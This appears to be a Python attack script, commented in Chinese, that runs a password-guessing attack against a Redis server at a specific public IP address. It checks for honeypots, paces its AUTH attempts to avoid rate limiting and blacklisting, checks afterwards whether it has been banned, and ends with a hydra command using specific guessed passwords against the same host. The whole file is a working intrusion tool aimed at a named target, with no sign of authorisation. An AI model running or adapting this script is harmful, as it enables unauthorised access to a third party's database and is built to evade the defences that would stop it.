#!/usr/bin/env python3
# 公网 Redis 口令字典判真骨架（串行单发 + 异常即停 + 事后封禁复核）
# 要点：并发 1、发送间隔 >=0.2s、只判 +OK，其它一律记录不臆断
import socket, time, json

HOST, PORT = "13.215.180.202", 6379
INTERVAL = 0.20

def enc(*args):
    out = b"*%d\r\n" % len(args)
    for a in args:
        a = a.encode("utf-8", "surrogateescape") if isinstance(a, str) else a
        out += b"$%d\r\n%s\r\n" % (len(a), a)
    return out

def recv_line(s, buf=b""):
    while b"\r\n" not in buf:
        d = s.recv(4096)
        if not d:
            return None, b""
        buf += d
    line, rest = buf.split(b"\r\n", 1)
    return line, rest

# ---- 0) 基线三态：区分真实 Redis 与蜜罐 ----
s = socket.create_connection((HOST, PORT), timeout=10); s.settimeout(10)
s.sendall(enc("PING")); print("PING ->", recv_line(s)[0].decode())            # -NOAUTH
s.sendall(enc("AUTH", "zz-wrongpw")); print("AUTH wrong ->", recv_line(s)[0].decode())  # -WRONGPASS
s.sendall(enc("AUTH")); print("AUTH noargs ->", recv_line(s)[0].decode())      # -ERR wrong number of arguments
s.close()

# ---- 1) 串行单发 ----
cands = [l.rstrip("\n") for l in open("candidates.txt", encoding="utf-8")]
s = socket.create_connection((HOST, PORT), timeout=10); s.settimeout(10)
hit, last_send, anomalies, replies = None, 0.0, [], {}
for i, pw in enumerate(cands, 1):
    g = time.time() - last_send
    if g < INTERVAL: time.sleep(INTERVAL - g)
    last_send = time.time()
    s.sendall(enc("AUTH", pw))
    line, _ = recv_line(s)
    if line is None:                      # 连接被重置 -> 立即停手
        anomalies.append((i, pw, "closed")); break
    txt = line.decode("utf-8", "replace")
    replies[txt] = replies.get(txt, 0) + 1
    if txt.startswith("+OK"):
        hit = pw; break
    if not txt.startswith("-WRONGPASS"):  # 任何非 WRONGPASS 都是异常信号
        anomalies.append((i, pw, txt))
print("hit=%r replies=%r anomalies=%r" % (hit, replies, anomalies))

# ---- 2) post-check：区分"口令错"与"已被封" ----
s.close()
s = socket.create_connection((HOST, PORT), timeout=10); s.settimeout(10)
s.sendall(enc("PING")); print("post PING ->", recv_line(s)[0].decode())
s.sendall(enc("AUTH", "zz-postcheck")); print("post AUTH ->", recv_line(s)[0].decode())
s.close()
# 判否口径：全部 -WRONGPASS 且 post-check 仍 -NOAUTH/-WRONGPASS => 口令不在集合内，且无限速/拉黑

# ---- 3) 独立复核（成熟工具）----
# printf '%s\n' upay upay123 decy666!@ 6966000 > hydra_pw.txt
# hydra -P hydra_pw.txt -t 1 -W 3 -f -I -s 6379 13.215.180.202 redis
# 注意：hydra 的 redis 模块不接受 -l/-L/-C，只能 -p/-P（用户名走 AUTH 双参时不适用）